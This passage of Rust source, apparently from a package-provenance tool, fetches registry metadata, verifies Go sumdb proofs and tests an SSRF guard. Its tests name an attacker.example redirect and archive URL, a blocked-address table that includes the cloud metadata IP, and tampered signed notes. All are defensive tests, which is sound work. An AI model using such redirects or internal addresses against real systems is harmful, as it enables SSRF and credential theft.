                        .insert(format!("{prefix}:{filename}"), sha.to_ascii_lowercase());
                }
                if let Some(up) = f.get("upload_time_iso_8601").and_then(|x| x.as_str()) {
                    if earliest_upload.as_deref().is_none_or(|cur| up < cur) {
                        earliest_upload = Some(up.to_string());
                    }
                }
                if let Some(u) = f.get("url").and_then(|x| x.as_str()) {
                    meta.artifact_urls
                        .insert(format!("{prefix}:{filename}"), u.to_string());
                    if meta.archive_url.is_none() {
                        meta.archive_url = Some(u.to_string());
                    }
                }
                if f.get("yanked").and_then(|x| x.as_bool()).unwrap_or(false) {
                    meta.yanked = true;
                }
            }
            meta.published_at = earliest_upload;
        }

        Ok(Some(meta))
    }

    fn fetch_npm_meta(
        &self,
        name: &str,
        version: &str,
    ) -> Result<Option<RegistryPackageMeta>, String> {
        let encoded = name.replace('/', "%2f");
        let url = format!(
            "{}/{encoded}",
            self.endpoints.npm_base.trim_end_matches('/')
        );
        let Some(bytes) = self.get_bytes_bounded(&url, MAX_METADATA_BODY_BYTES)? else {
            return Ok(None);
        };
        let v: serde_json::Value = serde_json::from_slice(&bytes)
            .map_err(|e| format!("invalid npm packument for {name}: {e}"))?;

        let Some(ver_obj) = v.get("versions").and_then(|vs| vs.get(version)) else {
            return Ok(None);
        };

        let mut meta = RegistryPackageMeta::default();
        if let Some(ts) = v
            .get("time")
            .and_then(|t| t.get(version))
            .and_then(|x| x.as_str())
        {
            meta.published_at = Some(ts.to_string());
        }
        if let Some(user) = ver_obj
            .get("_npmUser")
            .and_then(|u| u.get("name"))
            .and_then(|x| x.as_str())
        {
            meta.publisher = Some(user.to_string());
        }
        if let Some(ms) = ver_obj.get("maintainers").and_then(|x| x.as_array()) {
            for m in ms {
                if let Some(n) = m.get("name").and_then(|x| x.as_str()) {
                    meta.maintainers.push(n.to_string());
                }
            }
        }
        if let Some(dep) = ver_obj.get("deprecated").and_then(|x| x.as_str()) {
            if !dep.trim().is_empty() {
                meta.deprecated = Some(dep.to_string());
            }
        }
        if let Some(repo) = ver_obj.get("repository") {
            if let Some(s) = repo.as_str() {
                meta.repository_url = Some(s.to_string());
            } else if let Some(u) = repo.get("url").and_then(|x| x.as_str()) {
                meta.repository_url = Some(u.to_string());
            }
        }
        if let Some(dist) = ver_obj.get("dist") {
            if let Some(integ) = dist.get("integrity").and_then(|x| x.as_str()) {
                meta.checksums
                    .insert("tarball".to_string(), integ.to_string());
            }
            if let Some(tb) = dist.get("tarball").and_then(|x| x.as_str()) {
                meta.archive_url = Some(tb.to_string());
            }
            meta.has_provenance = dist.get("attestations").is_some();
        }

        Ok(Some(meta))
    }

    fn fetch_go_meta(
        &self,
        module: &str,
        version: &str,
    ) -> Result<Option<RegistryPackageMeta>, String> {
        let esc_mod = escape_go_path(module);
        let esc_ver = escape_go_path(version);
        let lookup_url = format!(
            "{}/lookup/{esc_mod}@{esc_ver}",
            self.endpoints.go_sumdb_base.trim_end_matches('/')
        );
        let mut meta = RegistryPackageMeta::default();
        let mut found = false;

        if let Some(bytes) = self.get_bytes_bounded(&lookup_url, MAX_METADATA_BODY_BYTES)? {
            let text = String::from_utf8_lossy(&bytes);
            if let Some((top, note_part)) = text.split_once("\n\n") {
                let mut lines = top.lines();
                if let Some(id_str) = lines.next() {
                    if let Ok(record_id) = id_str.trim().parse::<u64>() {
                        found = true;
                        let rec_lines: Vec<&str> = lines.collect();
                        let record_text = format!("{}\n", rec_lines.join("\n"));
                        for rl in &rec_lines {
                            let p: Vec<&str> = rl.split_whitespace().collect();
                            if p.len() == 3 {
                                if p[1].ends_with("/go.mod") {
                                    meta.checksums
                                        .insert("go:mod".to_string(), p[2].to_string());
                                } else {
                                    meta.checksums
                                        .insert("go:zip".to_string(), p[2].to_string());
                                }
                            }
                        }
                        meta.go_sumdb_proof = Some(GoSumdbProof {
                            record_id,
                            record_text,
                            signed_note: note_part.to_string(),
                            verifier_key: Some(self.endpoints.go_sumdb_verifier_key.clone()),
                            inclusion_hashes: Vec::new(),
                        });
                    }
                }
            }
        }

        // Go module proxy `.info` for publish timestamp
        let proxy = self.endpoints.go_proxy_base.trim_end_matches('/');
        let info_url = format!("{proxy}/{esc_mod}/@v/{esc_ver}.info");
        if let Ok(Some(bytes)) = self.get_bytes_bounded(&info_url, MAX_METADATA_BODY_BYTES) {
            if let Ok(v) = serde_json::from_slice::<serde_json::Value>(&bytes) {
                found = true;
                if let Some(t) = v.get("Time").and_then(|x| x.as_str()) {
                    meta.published_at = Some(t.to_string());
                }
            }
        }
        if found {
            // The module proxy serves the module zip whose dirhash go.sum records.
            meta.archive_url = Some(format!("{proxy}/{esc_mod}/@v/{esc_ver}.zip"));
        }

        Ok(if found { Some(meta) } else { None })
    }
}

impl EvidenceProvider for LiveRegistryProvider {
    fn mode(&self) -> TransparencyMode {
        TransparencyMode::Online
    }

    /// Only official-registry packages are looked up: custom registries, git and tarball
    /// sources are never attributed official metadata (and are not contacted).
    fn fetch_metadata(&self, req: &EvidenceRequest) -> Result<Option<RegistryPackageMeta>, String> {
        if !req.origin.is_official() {
            return Ok(None);
        }
        let (name, version) = (req.name.as_str(), req.version.as_str());
        match req.ecosystem.registry_family() {
            RegistryFamily::Cargo => self.fetch_cargo_meta(name, version),
            RegistryFamily::Pypi => self.fetch_pypi_meta(name, version),
            RegistryFamily::Npm => self.fetch_npm_meta(name, version),
            RegistryFamily::Go => self.fetch_go_meta(name, version),
        }
    }

    fn fetches_archives(&self) -> bool {
        self.fetch_archives
    }

    fn fetch_archive(
        &self,
        req: &EvidenceRequest,
        target: &ArchiveTarget<'_>,
    ) -> Result<Option<Vec<u8>>, EvidenceError> {
        if !self.fetch_archives || !req.origin.is_official() {
            return Ok(None);
        }
        // The URL must come from registry metadata; it is still re-validated against the
        // registry host allowlist before any connection is made.
        let Some(url) = target.url else {
            return Ok(None);
        };
        self.validate_url(url).map_err(EvidenceError::Unavailable)?;
        self.get_bytes_bounded(url, self.max_archive_bytes)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;
    use std::net::TcpListener;
    use std::thread;

    #[test]
    fn verifies_valid_go_sumdb_ed25519_note_and_rfc6962_inclusion_and_rejects_tamper() {
        let official = parse_c2sp_verifier_key(OFFICIAL_GO_SUMDB_KEY)
            .expect("official sum.golang.org verifier key must parse");
        assert_eq!(official.name, "sum.golang.org");

        let seed = [0x42u8; 32];
        let rec = "github.com/gorilla/mux v1.8.1 h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY=\ngithub.com/gorilla/mux v1.8.1/go.mod h1:AKf9I4AEqPTmMytcMc0KkNouC66V3BtZ4qD5fmWSiMQ=\n";
        let proof = build_signed_go_sumdb_proof(
            seed,
            "sum.example.test",
            rec,
            Some("golang.org/x/sync v0.10.0 h1:AAA=\n"),
        );
        let trusted = [proof.verifier_key.clone().unwrap()];

        let verified = verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some("h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY="),
            None,
            &trusted,
        )
        .expect("valid signed note + 2-leaf RFC 6962 proof should verify");
        assert!(verified.note_signature_verified);
        assert!(verified.inclusion_verified);
        assert_eq!(verified.tree_size, 2);

        // Tamper hash expectation -> must fail!
        assert!(verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some("h1:WRONG="),
            None,
            &trusted
        )
        .is_err());

        // Tamper signed note body -> Ed25519 verification must fail!
        let mut bad = proof.clone();
        bad.signed_note = bad.signed_note.replace("\n2\n", "\n3\n");
        assert!(verify_go_sumdb_proof(
            &bad,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some("h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY="),
            None,
            &trusted,
        )
        .is_err());
    }

    #[test]
    fn ssrf_guard_blocks_private_metadata_ula_and_ipv4_mapped_ipv6() {
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(172, 16, 0, 1)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(192, 168, 1, 1)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(100, 64, 0, 1)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1)),
            false
        ));
        assert!(!is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1)),
            true
        ));
        // Even with allow_loopback=true, private & cloud metadata IPs stay blocked!
        assert!(is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
            true
        ));
        // IPv6 ULA fc00::/7 and link-local fe80::/10
        assert!(is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(0xfd00, 0, 0, 0, 0, 0, 0, 1)),
            true
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 1)),
            true
        ));
        // IPv4-mapped IPv6 form of the cloud metadata address is unwrapped and blocked
        let mapped_meta = Ipv4Addr::new(169, 254, 169, 254).to_ipv6_mapped();
        assert!(is_ssrf_blocked_ip(IpAddr::V6(mapped_meta), true));
        // An ordinary globally reachable address is allowed.
        assert!(!is_ssrf_blocked_ip(
            IpAddr::V4(Ipv4Addr::new(9, 9, 9, 9)),
            false
        ));
    }

    /// Table-driven classification against the IANA IPv4 special-purpose registry: every
    /// non-globally-reachable range is refused directly and in every embedded IPv6 form.
    #[test]
    fn ssrf_guard_refuses_iana_special_purpose_ipv4_ranges_in_all_forms() {
        let blocked = [
            Ipv4Addr::new(0, 1, 2, 3),         // "this network"
            Ipv4Addr::new(10, 9, 8, 7),        // private
            Ipv4Addr::new(100, 64, 0, 1),      // shared address space
            Ipv4Addr::new(169, 254, 1, 1),     // link-local
            Ipv4Addr::new(172, 20, 0, 1),      // private
            Ipv4Addr::new(192, 0, 0, 8),       // IETF protocol assignments
            Ipv4Addr::new(192, 0, 0, 170),     // NAT64 discovery
            Ipv4Addr::new(192, 0, 2, 10),      // documentation TEST-NET-1
            Ipv4Addr::new(192, 88, 99, 1),     // deprecated 6to4 relay anycast
            Ipv4Addr::new(192, 168, 0, 1),     // private
            Ipv4Addr::new(198, 18, 0, 1),      // benchmarking
            Ipv4Addr::new(198, 51, 100, 10),   // documentation TEST-NET-2
            Ipv4Addr::new(203, 0, 113, 10),    // documentation TEST-NET-3
            Ipv4Addr::new(224, 0, 0, 1),       // multicast
            Ipv4Addr::new(240, 0, 0, 1),       // reserved
            Ipv4Addr::new(255, 255, 255, 255), // limited broadcast
        ];
        let allowed = [
            Ipv4Addr::new(9, 9, 9, 9),
            Ipv4Addr::new(192, 0, 3, 1),
            Ipv4Addr::new(198, 51, 101, 1),
            Ipv4Addr::new(203, 0, 114, 1),
            Ipv4Addr::new(192, 88, 98, 1),
        ];
        let forms = |v4: Ipv4Addr| -> Vec<IpAddr> {
            let o = v4.octets();
            let hi = u16::from_be_bytes([o[0], o[1]]);
            let lo = u16::from_be_bytes([o[2], o[3]]);
            vec![
                IpAddr::V4(v4),
                IpAddr::V6(v4.to_ipv6_mapped()),
                IpAddr::V6(Ipv6Addr::new(0x64, 0xff9b, 0, 0, 0, 0, hi, lo)),
                IpAddr::V6(Ipv6Addr::new(0x2002, hi, lo, 0, 0, 0, 0, 1)),
            ]
        };
        for v4 in blocked {
            for ip in forms(v4) {
                assert!(is_ssrf_blocked_ip(ip, false), "{ip} must be refused");
                assert!(is_ssrf_blocked_ip(ip, true), "{ip} must be refused");
            }
        }
        for v4 in allowed {
            for ip in forms(v4) {
                assert!(!is_ssrf_blocked_ip(ip, false), "{ip} must be allowed");
            }
        }
        // Non-global IPv6 special-purpose blocks.
        for ip in [
            Ipv6Addr::new(0x2001, 0, 0x4136, 0xe378, 0x8000, 0x63bf, 0x3fff, 0xfdd2), // Teredo
            Ipv6Addr::new(0x2001, 0x2, 0, 0, 0, 0, 0, 1), // benchmarking
            Ipv6Addr::new(0x2001, 0x10, 0, 0, 0, 0, 0, 1), // ORCHID
            Ipv6Addr::new(0x0100, 0, 0, 0, 0, 0, 0, 1),   // discard-only
            Ipv6Addr::new(0x3fff, 0, 0, 0, 0, 0, 0, 1),   // documentation
            Ipv6Addr::new(0x5f00, 0, 0, 0, 0, 0, 0, 1),   // SRv6 SIDs
        ] {
            assert!(
                is_ssrf_blocked_ip(IpAddr::V6(ip), false),
                "{ip} must be refused"
            );
        }
    }

    #[test]
    fn sparse_index_paths_and_go_case_escaping() {
        assert_eq!(crates_io_sparse_path("a"), "1/a");
        assert_eq!(crates_io_sparse_path("cc"), "2/cc");
        assert_eq!(crates_io_sparse_path("syn"), "3/s/syn");
        assert_eq!(crates_io_sparse_path("Serde_JSON"), "se/rd/serde_json");
        assert_eq!(
            escape_go_path("github.com/BurntSushi/toml"),
            "github.com/!burnt!sushi/toml"
        );
    }

    #[test]
    fn live_registry_provider_fetches_crates_sparse_index_over_loopback_and_blocks_without_flag() {
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = listener.local_addr().unwrap().port();

        let handle = thread::spawn(move || {
            for _ in 0..2 {
                if let Ok((mut stream, _)) = listener.accept() {
                    let mut buf = [0u8; 1024];
                    let _ = stream.read(&mut buf);
                    let req = String::from_utf8_lossy(&buf);
                    let body = if req.contains("GET /to/ki/tokio") {
                        "{\"name\":\"tokio\",\"vers\":\"1.40.0\",\"cksum\":\"abcd1234\",\"yanked\":false}\n"
                    } else {
                        "{\"version\":{\"created_at\":\"2026-12-23T11:00:00Z\",\"published_by\":{\"login\":\"alice\"},\"checksum\":\"abcd1234\",\"yanked\":false}}"
                    };
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    );
                    let _ = stream.write_all(resp.as_bytes());
                }
            }
        });

        let base = format!("http://{}:{port}", Ipv4Addr::LOCALHOST);
        let endpoints = LiveRegistryEndpoints {
            crates_sparse_base: base.clone(),
            crates_api_base: base.clone(),
            ..LiveRegistryEndpoints::default()
        };

        // Without allow_local_registry -> refused!
        let strict = LiveRegistryProvider::new(endpoints.clone(), false, false);
        assert!(strict
            .fetch_metadata(&EvidenceRequest::official(
                Ecosystem::Cargo,
                "tokio",
                "1.40.0"
            ))
            .is_err());

        // With allow_local_registry -> succeeds against the loopback mock!
        let local = LiveRegistryProvider::new(endpoints, true, false);
        let meta = local
            .fetch_metadata(&EvidenceRequest::official(
                Ecosystem::Cargo,
                "tokio",
                "1.40.0",
            ))
            .unwrap()
            .expect("metadata returned");
        assert_eq!(
            meta.checksums.get("crate").map(String::as_str),
            Some("abcd1234")
        );
        assert_eq!(meta.publisher.as_deref(), Some("alice"));

        let _ = handle.join();
    }

    // -- hardening: transparency trust model, note parsing, SSRF ---------------------------

    const MUX_REC: &str = "github.com/gorilla/mux v1.8.1 h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY=\ngithub.com/gorilla/mux v1.8.1/go.mod h1:AKf9I4AEqPTmMytcMc0KkNouC66V3BtZ4qD5fmWSiMQ=\n";
    const MUX_ZIP: &str = "h1:TuBL49tXwgrFYWhqrNgrUNEY92u81SPhu7sTdzQEiWY=";
    const MUX_MOD: &str = "h1:AKf9I4AEqPTmMytcMc0KkNouC66V3BtZ4qD5fmWSiMQ=";

    fn test_proof() -> (GoSumdbProof, String) {
        let proof = build_signed_go_sumdb_proof(
            [0x42u8; 32],
            "sum.example.test",
            MUX_REC,
            Some("golang.org/x/sync v0.10.0 h1:AAA=\n"),
        );
        let key = proof.verifier_key.clone().unwrap();
        (proof, key)
    }

    #[test]
    fn sumdb_self_keyed_proof_is_rejected_without_configured_key() {
        let (proof, key) = test_proof();
        let err = verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &[],
        )
        .expect_err("proof carrying its own verifier key must not be trusted");
        assert!(err.to_string().contains("not trusted"), "{err}");

        // Same proof with the verifier key stripped: still only the pinned key is tried.
        let mut stripped = proof.clone();
        stripped.verifier_key = None;
        assert!(verify_go_sumdb_proof(
            &stripped,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &[]
        )
        .is_err());

        // Explicitly configured key is accepted.
        let ok = verify_go_sumdb_proof(
            &stripped,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            Some(MUX_MOD),
            std::slice::from_ref(&key),
        )
        .expect("configured key verifies");
        assert!(ok.note_signature_verified && ok.inclusion_verified);
    }

    #[test]
    fn sumdb_go_mod_line_is_checked_against_signed_record() {
        let (proof, key) = test_proof();
        let keys = [key];
        assert!(verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            None,
            Some(MUX_MOD),
            &keys
        )
        .is_ok());
        let err = verify_go_sumdb_proof(
            &proof,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            Some("h1:WRONGMOD="),
            &keys,
        )
        .expect_err("go.mod hash mismatch must fail");
        assert!(err.to_string().contains("go.mod"), "{err}");
    }

    #[test]
    fn sumdb_note_rejects_malformed_signature_lines() {
        let (proof, key) = test_proof();
        let keys = [key];
        let mut bad = proof.clone();
        bad.signed_note = bad
            .signed_note
            .replacen("\n\n", "\n\nnot-a-signature-line\n", 1);
        assert!(verify_go_sumdb_proof(
            &bad,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &keys
        )
        .is_err());
    }

    #[test]
    fn sumdb_note_requires_trailing_newline() {
        let (proof, key) = test_proof();
        let keys = [key];
        let mut bad = proof.clone();
        bad.signed_note = bad.signed_note.trim_end_matches('\n').to_string();
        assert!(verify_go_sumdb_proof(
            &bad,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &keys
        )
        .is_err());
    }

    #[test]
    fn sumdb_note_splits_on_last_blank_line() {
        // Go's note package treats everything before the LAST blank line as the signed body.
        // Injecting an extra blank-line section must therefore invalidate the signature.
        let (proof, key) = test_proof();
        let keys = [key];
        let mut bad = proof.clone();
        bad.signed_note = bad
            .signed_note
            .replacen("\n\n", "\n\n\u{2014} injected AAAA\n\n", 1);
        assert!(verify_go_sumdb_proof(
            &bad,
            "github.com/gorilla/mux",
            "v1.8.1",
            Some(MUX_ZIP),
            None,
            &keys
        )
        .is_err());
    }

    fn sha_leaf(data: &[u8]) -> [u8; 32] {
        let mut h = Sha256::new();
        h.update([0u8]);
        h.update(data);
        h.finalize().into()
    }

    fn sha_node(l: &[u8; 32], r: &[u8; 32]) -> [u8; 32] {
        let mut h = Sha256::new();
        h.update([1u8]);
        h.update(l);
        h.update(r);
        h.finalize().into()
    }

    fn split_point(n: usize) -> usize {
        let mut k = 1;
        while k * 2 < n {
            k *= 2;
        }
        k
    }

    /// RFC 6962 section 2.1 Merkle Tree Hash, written independently of the verifier.
    fn mth(leaves: &[[u8; 32]]) -> [u8; 32] {
        if leaves.len() == 1 {
            return leaves[0];
        }
        let k = split_point(leaves.len());
        sha_node(&mth(&leaves[..k]), &mth(&leaves[k..]))
    }

    /// RFC 6962 section 2.1.1 audit path PATH(m, D[n]).
    fn audit_path(m: usize, leaves: &[[u8; 32]]) -> Vec<[u8; 32]> {
        if leaves.len() == 1 {
            return Vec::new();
        }
        let k = split_point(leaves.len());
        if m < k {
            let mut p = audit_path(m, &leaves[..k]);
            p.push(mth(&leaves[k..]));
            p
        } else {
            let mut p = audit_path(m - k, &leaves[k..]);
            p.push(mth(&leaves[..k]));
            p
        }
    }

    #[test]
    fn rfc6962_inclusion_non_power_of_two_seven_leaves() {
        let data: Vec<String> = (0..7).map(|i| format!("record {i}\n")).collect();
        let leaves: Vec<[u8; 32]> = data.iter().map(|d| sha_leaf(d.as_bytes())).collect();
        let root = mth(&leaves);
        for idx in [0usize, 5, 6] {
            let path = audit_path(idx, &leaves);
            let computed =
                compute_rfc6962_inclusion_root(idx as u64, 7, data[idx].as_bytes(), &path)
                    .expect("valid path");
            assert_eq!(computed, root, "leaf {idx}");
        }
        // Wrong index with a valid path must not reproduce the root.
        let path5 = audit_path(5, &leaves);
        assert_ne!(
            compute_rfc6962_inclusion_root(5, 7, data[4].as_bytes(), &path5).unwrap(),
            root
        );
        // Exhaustive sweep over small tree sizes.
        for n in 1..=17usize {
            let lv: Vec<[u8; 32]> = (0..n).map(|i| sha_leaf(&[i as u8])).collect();
            let r = mth(&lv);
            for m in 0..n {
                let p = audit_path(m, &lv);
                assert_eq!(
                    compute_rfc6962_inclusion_root(m as u64, n as u64, &[m as u8], &p).unwrap(),
                    r,
                    "n={n} m={m}"
                );
            }
        }
    }

    #[test]
    fn ssrf_guard_blocks_embedded_ipv4_and_reserved_ipv6() {
        let meta = Ipv4Addr::new(169, 254, 169, 254).octets();
        let embed = |prefix: [u16; 6], v4: [u8; 4]| {
            let s = [
                prefix[0],
                prefix[1],
                prefix[2],
                prefix[3],
                prefix[4],
                prefix[5],
                u16::from_be_bytes([v4[0], v4[1]]),
                u16::from_be_bytes([v4[2], v4[3]]),
            ];
            IpAddr::V6(Ipv6Addr::new(
                s[0], s[1], s[2], s[3], s[4], s[5], s[6], s[7],
            ))
        };
        // NAT64 well-known prefix with private/metadata/loopback targets.
        assert!(is_ssrf_blocked_ip(
            embed([0x64, 0xff9b, 0, 0, 0, 0], meta),
            true
        ));
        assert!(is_ssrf_blocked_ip(
            embed([0x64, 0xff9b, 0, 0, 0, 0], Ipv4Addr::LOCALHOST.octets()),
            true
        ));
        // NAT64 to a public address remains reachable.
        assert!(!is_ssrf_blocked_ip(
            embed(
                [0x64, 0xff9b, 0, 0, 0, 0],
                Ipv4Addr::new(9, 9, 9, 9).octets()
            ),
            false
        ));
        // 6to4 with embedded private address.
        let p = Ipv4Addr::new(10, 1, 2, 3).octets();
        assert!(is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(
                0x2002,
                u16::from_be_bytes([p[0], p[1]]),
                u16::from_be_bytes([p[2], p[3]]),
                0,
                0,
                0,
                0,
                1
            )),
            false
        ));
        // IPv4-compatible (deprecated) ::a.b.c.d
        assert!(is_ssrf_blocked_ip(embed([0, 0, 0, 0, 0, 0], meta), true));
        assert!(is_ssrf_blocked_ip(
            embed([0, 0, 0, 0, 0, 0], Ipv4Addr::new(9, 9, 9, 9).octets()),
            false
        ));
        // Site-local fec0::/10 and documentation 2001:db8::/32.
        assert!(is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(0xfec0, 0, 0, 0, 0, 0, 0, 1)),
            false
        ));
        assert!(is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(0x2001, 0x0db8, 0, 0, 0, 0, 0, 1)),
            false
        ));
        // Ordinary global unicast IPv6 stays allowed.
        assert!(!is_ssrf_blocked_ip(
            IpAddr::V6(Ipv6Addr::new(0x2a00, 0x1450, 0, 0, 0, 0, 0, 1)),
            false
        ));
    }

    /// Minimal loopback HTTP mock: serves `routes` (path -> raw HTTP response) for up to
    /// `max_conns` connections and returns the list of request lines it observed.
    fn spawn_mock(
        routes: Vec<(String, String)>,
        max_conns: usize,
    ) -> (u16, thread::JoinHandle<Vec<String>>) {
        spawn_mock_on(0, routes, max_conns)
    }

    /// [`spawn_mock`] on a chosen port (`0` = any free port).
    fn spawn_mock_on(
        port: u16,
        routes: Vec<(String, String)>,
        max_conns: usize,
    ) -> (u16, thread::JoinHandle<Vec<String>>) {
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, port)).unwrap();
        let port = listener.local_addr().unwrap().port();
        listener.set_nonblocking(true).unwrap();
        let handle = thread::spawn(move || {
            let mut seen = Vec::new();
            let deadline = std::time::Instant::now() + Duration::from_secs(5);
            while seen.len() < max_conns && std::time::Instant::now() < deadline {
                match listener.accept() {
                    Ok((mut stream, _)) => {
                        stream.set_nonblocking(false).unwrap();
                        let mut buf = [0u8; 2048];
                        let n = stream.read(&mut buf).unwrap_or(0);
                        let req = String::from_utf8_lossy(&buf[..n]).to_string();
                        let line = req.lines().next().unwrap_or("").to_string();
                        let path = line.split(' ').nth(1).unwrap_or("").to_string();
                        let resp = routes
                            .iter()
                            .find(|(p, _)| *p == path)
                            .map(|(_, r)| r.clone())
                            .unwrap_or_else(|| {
                                "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                                    .to_string()
                            });
                        // Responses are Latin-1 strings (see `bin_body`): one char per byte.
                        let raw: Vec<u8> = resp.chars().map(|c| c as u32 as u8).collect();
                        let _ = stream.write_all(&raw);
                        seen.push(line);
                    }
                    Err(_) => thread::sleep(Duration::from_millis(10)),
                }
            }
            seen
        });
        (port, handle)
    }

    fn ok_body(body: &str) -> String {
        format!(
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        )
    }

    fn loopback_base(port: u16) -> String {
        format!("http://{}:{port}", Ipv4Addr::LOCALHOST)
    }

    #[test]
    fn live_redirect_with_relative_location_is_resolved_and_revalidated() {
        let routes = vec![
            (
                "/start/x".to_string(),
                "HTTP/1.1 302 Found\r\nLocation: /moved/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                    .to_string(),
            ),
            ("/moved/x".to_string(), ok_body("payload")),
        ];
        let (port, handle) = spawn_mock(routes, 2);
        let base = loopback_base(port);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                crates_sparse_base: base.clone(),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        let got = provider
            .get_bytes_bounded(&format!("{base}/start/x"), 1024)
            .expect("relative redirect followed")
            .expect("body");
        assert_eq!(got, b"payload");
        let seen = handle.join().unwrap();
        assert_eq!(seen.len(), 2, "{seen:?}");
    }

    #[test]
    fn live_redirect_to_non_allowlisted_host_is_refused() {
        let routes = vec![(
            "/start/x".to_string(),
            "HTTP/1.1 302 Found\r\nLocation: https://attacker.example/x\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                .to_string(),
        )];
        let (port, handle) = spawn_mock(routes, 1);
        let base = loopback_base(port);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                crates_sparse_base: base.clone(),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        let err = provider
            .get_bytes_bounded(&format!("{base}/start/x"), 1024)
            .expect_err("redirect off the allowlist must be refused");
        assert!(err.to_string().contains("allowlist"), "{err}");
        let _ = handle.join();
    }

    #[test]
    fn live_loopback_requires_literal_loopback_host() {
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        listener.set_nonblocking(true).unwrap();
        let port = listener.local_addr().unwrap().port();
        let base = format!("http://localhost:{port}");
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                crates_sparse_base: base.clone(),
                crates_api_base: base.clone(),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        assert!(provider
            .get_bytes_bounded(&format!("{base}/x"), 1024)
            .is_err());
        assert!(
            listener.accept().is_err(),
            "hostname resolving to loopback must not be connected to"
        );
    }

    #[test]
    fn live_fetch_archive_refuses_non_registry_hosts_without_network() {
        let provider = LiveRegistryProvider::new(LiveRegistryEndpoints::default(), false, true);
        let err = provider
            .fetch_archive(
                &EvidenceRequest::official(Ecosystem::Pnpm, "left-pad", "1.3.0"),
                &ArchiveTarget {
                    artifact: None,
                    url: Some("https://attacker.example/left-pad-1.3.0.tgz"),
                },
            )
            .expect_err("non-registry archive host refused");
        assert!(err.to_string().contains("allowlist"), "{err}");

        // Even with --allow-local-registry, a hostname is not a literal loopback address.
        let listener = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        listener.set_nonblocking(true).unwrap();
        let port = listener.local_addr().unwrap().port();
        let local = LiveRegistryProvider::new(LiveRegistryEndpoints::default(), true, true);
        assert!(local
            .fetch_archive(
                &EvidenceRequest::official(Ecosystem::Pnpm, "left-pad", "1.3.0"),
                &ArchiveTarget {
                    artifact: None,
                    url: Some(&format!("http://localhost:{port}/x.tgz")),
                },
            )
            .is_err());
        assert!(listener.accept().is_err(), "no request may reach the host");
    }

    #[test]
    fn live_crates_dl_path_is_made_absolute_and_publisher_is_not_a_maintainer() {
        let routes = vec![
            (
                "/to/ki/tokio".to_string(),
                ok_body("{\"name\":\"tokio\",\"vers\":\"1.40.0\",\"cksum\":\"abcd1234\",\"yanked\":false}\n"),
            ),
            (
                "/api/v1/crates/tokio/1.40.0".to_string(),
                ok_body("{\"version\":{\"created_at\":\"2026-12-23T11:00:00Z\",\"published_by\":{\"login\":\"alice\"},\"checksum\":\"abcd1234\",\"yanked\":false,\"dl_path\":\"/api/v1/crates/tokio/1.40.0/download\"}}"),
            ),
        ];
        let (port, handle) = spawn_mock(routes, 2);
        let base = loopback_base(port);
        let provider = LiveRegistryProvider::new(
            LiveRegistryEndpoints {
                crates_sparse_base: base.clone(),
                crates_api_base: format!("{base}/api/v1/crates"),
                ..LiveRegistryEndpoints::default()
            },
            true,
            false,
        );
        let meta = provider
            .fetch_metadata(&EvidenceRequest::official(
                Ecosystem::Cargo,
                "tokio",
                "1.40.0",
            ))
            .unwrap()
